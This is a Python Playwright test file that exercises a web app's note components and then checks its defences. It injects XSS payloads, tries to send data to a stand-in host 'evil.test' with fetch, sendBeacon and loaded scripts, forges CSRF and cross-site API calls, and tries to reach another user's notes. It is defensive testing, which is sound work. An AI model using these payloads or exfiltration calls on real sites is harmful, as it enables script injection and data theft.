"""Uses the components like a person would, in a real browser, then attacks them."""
import json, sys, time, uuid, urllib.request, urllib.error
from playwright.sync_api import sync_playwright
U = sys.argv[1]; shot = sys.argv[2] if len(sys.argv) > 2 else None
n = 0
def ok(name, c, more=""):
    global n
    if not c: print("FAILED:", name, more); sys.exit(1)
    n += 1
XSS = ['<img src=x onerror=alert(1)>', '"><script>alert(1)</script>', "</div><svg onload=alert(1)>", "javascript:alert(1)", "{{constructor}}", "' onfocus=alert(1) x='"]
def join(c, who):
    g = c.new_page(); e = uuid.uuid4().hex[:8] + "@ex.com"
    g.goto(U + "/join"); g.fill("[name=email]", e); g.fill("[name=password]", "correct horse 42"); g.fill("[name=name]", who); g.click("text=Sign up")
    g.fill("[name=email]", e); g.fill("[name=password]", "correct horse 42"); g.click("button:has-text('Log in')"); return g
with sync_playwright() as p:
    b = p.chromium.launch(); c = b.new_context(viewport={"width": 390, "height": 844}); errs, ran, asked = [], [], []
    c.on("page", lambda g: (g.on("console", lambda m: errs.append(m.text) if m.type == "error" else None), g.on("pageerror", lambda x: errs.append(str(x))), g.on("dialog", lambda d: (ran.append(d.message), d.dismiss())), g.on("request", lambda r: asked.append(r.url))))
    who = "Asha </div><script>alert(9)</script>"
    g = join(c, who)
    card = lambda t: g.locator(".card", has=g.locator("h2", has_text=t))
    def add(title, body="hi", cost=None):
        g.get_by_label("Title").fill(title); g.get_by_label("Body").fill(body); g.get_by_label("Cost").fill(cost or ""); g.click("text=Add")
    ok("component shows", g.locator("h2").first.inner_text() == "Notes for " + who, g.inner_text("main"))
    ok("empty list", "Nothing here" in g.inner_text("main"))
    add("First", "one", "12.50"); card("First").wait_for()
    ok("money", "Cost 12.50" in card("First").inner_text(), card("First").inner_text()); ok("inputs cleared", g.get_by_label("Title").input_value() == "" and g.get_by_label("Body").input_value() == "")
    add("Second"); card("Second").wait_for(); ok("function in browser", "Total 2 half 1" in g.inner_text("main"), g.inner_text("main"))
    g.get_by_label("Search").fill("fir"); g.wait_for_function("document.querySelectorAll('.card').length==1"); ok("filter keeps focus", g.evaluate("document.activeElement.value") == "fir")
    g.get_by_label("Search").fill("")
    card("Second").get_by_text("Toggle").click(); g.locator(".s_Done").wait_for(); ok("style with condition", "Second" in g.locator(".s_Done").inner_text() and g.locator(".s_Done").count() == 1)
    ok("css applied", g.evaluate("getComputedStyle(document.querySelector('.s_Board')).display") == "grid" and g.evaluate("getComputedStyle(document.querySelector('.s_Done')).animationName") == "m_Pop")
    card("First").get_by_text("Delete").click(); ok("own state per row", g.get_by_text("Really delete").count() == 1); g.get_by_text("Really delete").click(); card("First").wait_for(state="detached")
    ok("other row untouched", card("Second").count() == 1)
    add("bad"); g.get_by_text("Problem: Pick a better title").wait_for(); ok("typed text kept", g.get_by_label("Title").input_value() == "bad")
    errs[:] = [e for e in errs if "422" not in e]
    add("", ""); g.get_by_text("Problem:").wait_for(); ok("server checks again", "title" in g.locator("p", has_text="Problem").inner_text().lower(), g.inner_text("main")); errs[:] = [e for e in errs if "422" not in e and "400" not in e]
    g.get_by_label("Cost").fill("99999"); ok("wrong number marked", g.get_by_label("Cost").get_attribute("aria-invalid") == "true", g.inner_text("main"))
    g.get_by_label("Title").fill("Wrong cost"); g.click("text=Add"); g.get_by_text("Problem: Cost must be between 0.00 and 1,000.00").wait_for(); ok("wrong number never sent", card("Wrong cost").count() == 0); g.get_by_label("Cost").fill("")
    for _ in range(5): g.click("button:has-text('Clicks')")
    ok("clicks", "clicks 5" in g.inner_text("main"), g.inner_text("main"))
    g.evaluate("(() => { const b = [...document.querySelectorAll('button')].find(b => b.textContent === 'Add'); window.b = b })()"); g.get_by_label("Title").fill("Once"); g.evaluate("b.click(), b.click(), b.click()"); card("Once").first.wait_for(); time.sleep(.4); ok("three fast clicks add one", card("Once").count() == 1)
    for x in XSS: add(x, x); g.locator("h2", has_text=x).first.wait_for()
    ok("attacks shown as text", all(g.locator("h2", has_text=x).count() == 1 for x in XSS))
    if shot: g.screenshot(path=shot, full_page=True)
    g.reload(); g.locator("h2", has_text=XSS[1]).wait_for(); ok("saved, and safe after reload", all(g.locator("h2", has_text=x).count() == 1 for x in XSS) and g.locator("main script, main img, main svg").count() == 0)
    ok("state reset", "clicks 0" in g.inner_text("main"))
    card("Second").get_by_text("Open").click(); g.wait_for_url("**/note/*"); ok("link", g.inner_text("h1") == "Second"); ok("page without components has no script", g.locator("script").count() == 0)
    g.goto(U + "/hi"); g.get_by_label("Name").fill("Ravi"); g.get_by_text("Answer: Hello Ravi").wait_for(); n += 1
    g.goto(U)
    ok("nothing went to other sites", all(u.startswith(U) for u in asked), [u for u in asked if not u.startswith(U)]); ok("no errors", not errs, errs); ok("no script ran", not ran, ran)
    # An attacker who can already change the page still can't run code, load anything or read the login.
    js = lambda s: g.evaluate("async () => { try { " + s + " } catch (e) { return 'STOPPED ' + e.name } }")
    ok("login cookie hidden", js("return document.cookie") == "")
    ok("innerHTML", "STOPPED" in js("document.querySelector('main').innerHTML = '<img src=x>'; return 'RAN'"))
    # Later, because the test tool lifts this rule while it is running code itself
    later = lambda c: js("return await new Promise(r => setTimeout(() => { try { " + c + "; r('RAN') } catch (e) { r('STOPPED') } }, 20))")
    ok("eval", later("window.eval('1')") == "STOPPED"); ok("new Function", later("new Function('return 1')()") == "STOPPED")
    ok("script from another site", "STOPPED" in js("const s = document.createElement('script'); s.src = 'https://evil.test/x.js'; document.body.append(s); return 'RAN'"))
    ok("send data away", "STOPPED" in js("await fetch('https://evil.test/?' + document.title); return 'SENT'")); before = len(asked)
    js("const i = new Image(); i.src = 'https://evil.test/a'; document.body.append(i); navigator.sendBeacon('https://evil.test/b'); const f = document.createElement('iframe'); f.src = 'https://evil.test/c'; document.body.append(f); return ''"); time.sleep(.3)
    ok("handlers in html", js("const d = document.createElement('div'); d.setAttribute('onclick', 'window.hacked = 1'); document.body.append(d); d.click(); return String(window.hacked)") in ("undefined", "STOPPED TypeError"))
    ok("the helper can't be changed", js("K.ask = () => 1; return String(K.ask).length > 50 ? 'SAME' : 'CHANGED'") == "SAME")
    # Straight to the endpoints
    ck = {x["name"]: x["value"] for x in c.cookies()}; cookie = "; ".join(f"{k}={v}" for k, v in ck.items()); check = g.locator('meta[name="kaval"]').get_attribute("content")
    note = [u for u in g.eval_on_selector_all("a", "l => l.map(a => a.href)") if "/note/" in u][0].split("/")[-1]
    def call(i, v, **h):
        head = {"content-type": "application/json", "cookie": cookie, "x-kaval-check": check, "origin": U, "sec-fetch-site": "same-origin", **{k.replace("_", "-"): x for k, x in h.items()}}
        r = urllib.request.Request(f"{U}/_call/{i}", json.dumps(v).encode() if not isinstance(v, bytes) else v, {k: x for k, x in head.items() if x is not None})
        try: q = urllib.request.urlopen(r); return q.status, q.read()
        except urllib.error.HTTPError as x: return x.code, x.read()
        except urllib.error.URLError as x:
            if len(r.data) > 1_000_000 and isinstance(x.reason, (BrokenPipeError, ConnectionResetError)): return 413, b'cut off while sending'
            raise
    MAKE, DONE, DEL = 1, 2, 3
    good = {"title": "x", "body": "", "kind": "idea", "cost": None}
    s = call(MAKE, good); ok("good call works", s[0] == 200, s)
    for name, i, v, h, want in [
        ("no check code", MAKE, good, {"x_kaval_check": None}, 403), ("wrong check code", MAKE, good, {"x_kaval_check": "a" * len(check)}, 403), ("another site", MAKE, good, {"origin": "https://evil.test", "sec_fetch_site": "cross-site"}, 403),
        ("no login", MAKE, good, {"cookie": None}, 401), ("fake login", MAKE, good, {"cookie": "; ".join(k + "=abcd" for k in ck)}, 401), ("as a form", MAKE, b"title=x", {"content_type": "application/x-www-form-urlencoded"}, (400, 415, 422)), ("as plain text", MAKE, good, {"content_type": "text/plain"}, (400, 415, 422)),
        ("extra field", MAKE, {**good, "owner": str(uuid.uuid4())}, {}, (400, 422)), ("too long", MAKE, {**good, "title": "x" * 41}, {}, (400, 422)), ("wrong type", MAKE, {**good, "title": {"a": 1}}, {}, (400, 422)), ("huge", MAKE, b"[" * 3_000_000, {}, (400, 413, 422)), ("too much money", MAKE, {**good, "cost": 10**9}, {}, (400, 422)),
        ("endpoint no component uses", 0, {}, {}, 404), ("unknown endpoint", 99, {}, {}, 404)]:
        s = call(i, v, **h); ok(name, s[0] in (want if isinstance(want, tuple) else (want,)), s)
    c2 = b.new_context(); h2 = join(c2, "Bob"); cookie = "; ".join(f"{x['name']}={x['value']}" for x in c2.cookies()); check = h2.locator('meta[name="kaval"]').get_attribute("content")
    ok("own list only", "Total 0" in h2.inner_text("main"), h2.inner_text("main"))
    s = call(DONE, {"id": note, "done": True}); ok("change someone else's", s[0] == 404, s); s = call(DEL, {"id": note}); ok("delete someone else's", s[0] == 404, s)
    c2.clear_cookies(); h2.get_by_label("Title").fill("later"); h2.click("text=Add"); h2.wait_for_url("**/login*"); n += 1
    b.close()
print(f"components: {n}/{n} passed")
